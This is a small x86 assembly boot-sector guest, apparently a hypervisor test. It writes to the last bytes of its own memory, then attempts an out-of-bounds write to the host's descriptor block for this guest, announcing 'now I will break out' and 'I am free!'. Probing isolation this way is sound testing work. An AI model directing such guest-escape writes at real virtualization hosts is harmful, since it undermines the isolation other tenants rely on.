; a guest that uses the last of its memory, and then reaches for its host's
        bits 16
        org 0x7c00
        mov si, hello
        call print
        lgdt [table]
        mov eax, cr0
        or al, 1
        mov cr0, eax
        mov ax, 8
        mov ds, ax
        mov dword [dword 0x1ffffc], 1337
        mov si, attack
        call print
        mov dword [dword 0x18010000], 1337      ; the block that describes this very guest
        mov si, escaped
        call print
        hlt
print:  mov dx, 0x3f8
next:   lodsb
        test al, al
        jz done
        out dx, al
        jmp next
done:   ret
hello:   db "guest: the last bytes of my memory", 10, 0
attack:  db "guest: now I will break out", 10, 0
escaped: db "guest: I am free!", 10, 0
table:  dw 15
        dd segments
segments: dq 0, 0x00cf92000000ffff
